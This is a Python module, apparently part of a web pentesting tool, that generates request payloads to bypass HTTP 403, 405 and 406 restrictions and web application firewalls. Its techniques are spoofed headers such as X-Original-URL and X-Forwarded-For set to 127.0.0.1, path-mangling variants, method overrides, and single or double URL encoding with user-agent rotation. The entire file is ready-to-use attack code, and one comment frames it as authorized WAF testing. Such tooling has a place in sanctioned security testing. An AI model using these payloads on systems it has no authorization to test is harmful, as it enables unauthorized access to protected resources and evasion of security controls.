
import random
import urllib.parse

USER_AGENTS = ['Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36']

def get_403_payloads(path):
    path = path.strip()
    if not path.startswith('/'): path = '/' + path
    payloads = []
    header_sets = [
        {'X-Original-URL': path},
        {'X-Rewrite-URL': path},
        {'X-Custom-IP-Authorization': '127.0.0.1'},
        {'X-Forwarded-For': '127.0.0.1'},
        {'X-Host': '127.0.0.1'},
        {'X-Forwarded-Host': '127.0.0.1'},
        {'X-Remote-IP': '127.0.0.1'},
    ]
    path_sets = [
        path, f'/{path}', f'//{path}//', f'/./{path}/./', f'{path}%20', f'{path}%09',
        f'{path}/.', f'{path}//', f'/{path.upper()}', f'/{path.lower()}',
        f'/%2e/{path}', f'/{path}%2e', f'/{path}%2f.', f'/{path}/%20', f'/{path}/%09'
    ]
    for h in header_sets:
        payloads.append({'path': path, 'headers': h, 'reason': f'403 header bypass {list(h.keys())[0]}'})
    for p in path_sets:
        payloads.append({'path': p, 'headers': {}, 'reason': f'403 path bypass {p}'})
    return payloads

def get_405_payloads(path):
    return [
        {'method': 'GET', 'headers': {'X-HTTP-Method-Override': 'GET'}, 'reason': '405 override to GET'},
        {'method': 'POST', 'headers': {'X-HTTP-Method-Override': 'POST'}, 'reason': '405 override to POST'},
        {'method': 'OPTIONS', 'headers': {}, 'reason': '405 try OPTIONS'},
        {'method': 'HEAD', 'headers': {}, 'reason': '405 try HEAD'},
        {'method': 'PUT', 'headers': {}, 'reason': '405 try PUT'},
    ]

def get_406_payloads(path):
    return [
        {'headers': {'Accept': '*/*'}, 'reason': '406 Accept */*'},
        {'headers': {'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8'}, 'reason': '406 Accept html'},
        {'headers': {'Accept': 'application/json'}, 'reason': '406 Accept json'},
        {'headers': {'Accept': 'application/octet-stream'}, 'reason': '406 Accept octet-stream'},
    ]

def get_waf_payloads(path):
    # Encoding / normalization techniques for authorized WAF testing
    encoded = urllib.parse.quote(path)
    double_encoded = urllib.parse.quote(encoded)
    return [
        {'path': encoded, 'headers': {}, 'reason': 'WAF url encode'},
        {'path': double_encoded, 'headers': {}, 'reason': 'WAF double encode'},
        {'path': path, 'headers': {'User-Agent': random.choice(USER_AGENTS)}, 'reason': 'WAF UA rotate'},
    ]

def build_all_payloads(path):
    all_p = []
    all_p.extend(get_403_payloads(path))
    all_p.extend(get_405_payloads(path))
    all_p.extend(get_406_payloads(path))
    all_p.extend(get_waf_payloads(path))
    return all_p
